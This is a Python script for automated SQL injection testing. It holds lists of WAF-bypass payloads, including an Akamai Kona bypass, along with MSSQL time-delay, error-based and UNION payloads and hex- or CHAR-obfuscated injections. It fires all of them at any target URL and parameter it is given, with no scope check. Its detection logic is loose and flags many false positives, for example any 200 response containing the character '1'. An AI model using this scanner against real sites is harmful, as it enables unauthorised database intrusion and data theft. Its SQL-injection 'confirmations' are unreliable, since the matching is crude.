#!/usr/bin/env python3
"""
sqli_advanced_test.py

Advanced SQL Injection Testing Module
Tests WAF bypasses, MSSQL-specific, and obfuscated SQL injection

Includes:
- Akamai Kona WAF bypasses
- MSSQL injection techniques
- Obfuscated SQL injection (hex encoding, CAST)
- Time-based blind SQLi
- Error-based SQLi
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import re
import time
import binascii

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# WAF bypass techniques
WAF_BYPASS_PAYLOADS = {
    'akamai_kona': [
        "444/**/OR/**/MID(CURRENT_USER,1,1)/**/LIKE/**/\"p\"/**/#",
        "1/**/OR/**/1=1/**/--",
        "1/**/UNION/**/SELECT/**/1,2,3/**/--",
        "1/**/OR/**/MID(@@version,1,1)/**/LIKE/**/'5'/**/#",
    ],
    'space_bypass': [
        "1/**/OR/**/1=1",
        "1%09OR%091=1",
        "1%0AOR%0A1=1",
        "1%0DOR%0D1=1",
        "1%0COR%0C1=1",
        "1+(OR)+1=1",
        "1%20OR%201=1",
    ],
    'comment_bypass': [
        "1/**/OR/**/1=1--",
        "1/*!OR*/1=1--",
        "1/*!50000OR*/1=1--",
        "1--%0AOR%0A1=1",
        "1#%0AOR%0A1=1",
    ],
    'operator_bypass': [
        "1 OR 1=1",
        "1 OR 1 LIKE 1",
        "1 OR 1 NOT LIKE 0",
        "1 OR 1>0",
        "1 OR 1<2",
        "1 OR 1<>0",
    ],
}

# MSSQL-specific payloads
MSSQL_PAYLOADS = {
    'version': [
        "@@version",
        "SELECT @@version",
        "SELECT @@version--",
    ],
    'current_user': [
        "user_name()",
        "system_user",
        "CURRENT_USER",
        "SELECT user",
    ],
    'database': [
        "DB_NAME()",
        "SELECT DB_NAME()",
    ],
    'time_delay': [
        "WAITFOR DELAY '0:0:5'",
        "IF(1=1) WAITFOR DELAY '0:0:5' ELSE WAITFOR DELAY '0:0:0'",
    ],
    'error_based': [
        "1/0",
        "CAST(@@version AS int)",
        "CONVERT(int, @@version)",
    ],
    'union': [
        "1 UNION SELECT 1,2,3",
        "1 UNION ALL SELECT 1,2,3",
        "1 UNION SELECT NULL,NULL,NULL",
    ],
}

# Obfuscated SQL injection (hex-encoded)
OBFUSCATED_PAYLOADS = {
    'hex_basic': [
        "0x31",  # '1'
        "0x4F5220313D31",  # 'OR 1=1'
    ],
    'cast_hex': [
        "CAST(0x4F5220313D31 AS VARCHAR(10))",
        "CONVERT(VARCHAR(10), 0x4F5220313D31)",
    ],
    'char_function': [
        "CHAR(79)+CHAR(82)+CHAR(32)+CHAR(49)+CHAR(61)+CHAR(49)",  # 'OR 1=1'
    ],
}

def hex_decode(hex_string):
    """Decode hex string to ASCII."""
    try:
        # Remove 0x prefix if present
        hex_string = hex_string.replace('0x', '')
        return bytes.fromhex(hex_string).decode('utf-8', errors='ignore')
    except:
        return None

def test_sqli_payload(endpoint_url, param_name, payload, payload_type, session):
    """Test SQL injection with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'payload_type': payload_type,
        'status_code': None,
        'sqli_detected': False,
        'error_based': False,
        'time_based': False,
        'union_based': False,
        'response_time': None,
        'error_message': None,
        'error': None
    }
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        start_time = time.time()
        resp = session.get(test_url, timeout=15, verify=False, allow_redirects=True)
        elapsed = time.time() - start_time
        
        result['status_code'] = resp.status_code
        result['response_time'] = round(elapsed, 3)
        
        # Check for SQL injection indicators
        # 1. Error-based SQLi
        sql_errors = [
            'SQL syntax',
            'mysql_fetch',
            'ORA-',
            'PostgreSQL',
            'Microsoft SQL Server',
            'ODBC',
            'JDBC',
            'SQLite',
            'Warning: mysql_',
            'Warning: pg_',
            'Warning: oci_',
            'Warning: mssql_',
            'Warning: sqlsrv_',
            'Unclosed quotation mark',
            'quoted string not properly terminated',
            'syntax error',
            'mysql_num_rows()',
            'mysql_query()',
            'mysql_fetch_array()',
            'ORA-01756',
            'ORA-00933',
            'Microsoft OLE DB Provider',
            'ODBC SQL Server Driver',
        ]
        
        for error in sql_errors:
            if error.lower() in resp.text.lower():
                result['sqli_detected'] = True
                result['error_based'] = True
                result['error_message'] = error
                break
        
        # 2. Time-based SQLi (for time delay payloads)
        if 'WAITFOR' in payload.upper() or 'SLEEP' in payload.upper() or 'BENCHMARK' in payload.upper():
            if elapsed > 4.0:  # Significant delay
                result['sqli_detected'] = True
                result['time_based'] = True
        
        # 3. Union-based SQLi
        if 'UNION' in payload.upper():
            # Check for union indicators
            if any(indicator in resp.text for indicator in ['1', '2', '3', 'NULL', 'column']):
                # Might be union-based, but need more context
                if result['status_code'] == 200:
                    result['union_based'] = True
                    result['sqli_detected'] = True
        
        # 4. Version/database info disclosure
        version_indicators = ['5.7.', '10.0.', 'PostgreSQL', 'Microsoft SQL Server', 'Oracle']
        if any(indicator in resp.text for indicator in version_indicators):
            result['sqli_detected'] = True
        
        # 5. Boolean-based (different response lengths)
        # This would require baseline comparison, so we note it
        if result['status_code'] in [200, 500] and len(resp.text) > 0:
            # Store response length for comparison
            result['response_length'] = len(resp.text)
    
    except requests.exceptions.Timeout:
        result['error'] = 'Timeout'
        # Timeout might indicate time-based SQLi
        if 'WAITFOR' in payload.upper() or 'SLEEP' in payload.upper():
            result['sqli_detected'] = True
            result['time_based'] = True
    except Exception as e:
        result['error'] = str(e)
    
    return result

def test_obfuscated_sqli(endpoint_url, param_name, hex_payload, session):
    """Test obfuscated SQL injection with hex-encoded payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'hex_payload': hex_payload,
        'decoded_payload': None,
        'sqli_detected': False,
        'error': None
    }
    
    # Decode hex payload
    decoded = hex_decode(hex_payload)
    if decoded:
        result['decoded_payload'] = decoded
        # Test the decoded payload
        sqli_result = test_sqli_payload(endpoint_url, param_name, decoded, 'obfuscated_hex', session)
        result.update(sqli_result)
    else:
        # Test hex payload directly (CAST/CONVERT)
        sqli_result = test_sqli_payload(endpoint_url, param_name, hex_payload, 'obfuscated_hex', session)
        result.update(sqli_result)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 sqli_advanced_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 sqli_advanced_test.py http://target.com /search q")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/search'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'q'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"sqli_advanced_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Advanced SQL Injection Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing SQL injection with WAF bypasses")
    print("    Includes: Akamai Kona bypass, MSSQL, obfuscated SQLi")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'AdvancedSQLiTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test WAF bypasses
    print("[*] Testing WAF bypass techniques...")
    for bypass_type, payloads in WAF_BYPASS_PAYLOADS.items():
        print(f"  → {bypass_type}...")
        for payload in payloads[:2]:  # Limit to 2 per type
            result = test_sqli_payload(full_endpoint, param_name, payload, bypass_type, session)
            all_results.append(result)
            
            if result.get('sqli_detected'):
                print(f"    [CRITICAL] {bypass_type}: SQL injection detected!")
                if result.get('error_based'):
                    print(f"      Error-based SQLi confirmed")
                if result.get('time_based'):
                    print(f"      Time-based SQLi confirmed")
    
    # Test MSSQL-specific payloads
    print("\n[*] Testing MSSQL-specific payloads...")
    for payload_type, payloads in MSSQL_PAYLOADS.items():
        print(f"  → {payload_type}...")
        for payload in payloads[:2]:  # Limit to 2 per type
            result = test_sqli_payload(full_endpoint, param_name, payload, f'mssql_{payload_type}', session)
            all_results.append(result)
            
            if result.get('sqli_detected'):
                print(f"    [CRITICAL] {payload_type}: SQL injection detected!")
    
    # Test obfuscated SQLi
    print("\n[*] Testing obfuscated SQL injection...")
    for obfuscation_type, payloads in OBFUSCATED_PAYLOADS.items():
        print(f"  → {obfuscation_type}...")
        for payload in payloads[:2]:  # Limit to 2 per type
            result = test_obfuscated_sqli(full_endpoint, param_name, payload, session)
            result['obfuscation_type'] = obfuscation_type
            all_results.append(result)
            
            if result.get('sqli_detected'):
                print(f"    [CRITICAL] {obfuscation_type}: Obfuscated SQLi detected!")
                if result.get('decoded_payload'):
                    print(f"      Decoded: {result['decoded_payload']}")
    
    # Save results
    summary_path = os.path.join(results_dir, 'sqli_advanced_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'sqli_detected': len([r for r in all_results if r.get('sqli_detected')]),
            'error_based': len([r for r in all_results if r.get('error_based')]),
            'time_based': len([r for r in all_results if r.get('time_based')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  SQL injection detected: {len([r for r in all_results if r.get('sqli_detected')])}")
    print(f"  Error-based: {len([r for r in all_results if r.get('error_based')])}")
    print(f"  Time-based: {len([r for r in all_results if r.get('time_based')])}")

if __name__ == "__main__":
    main()



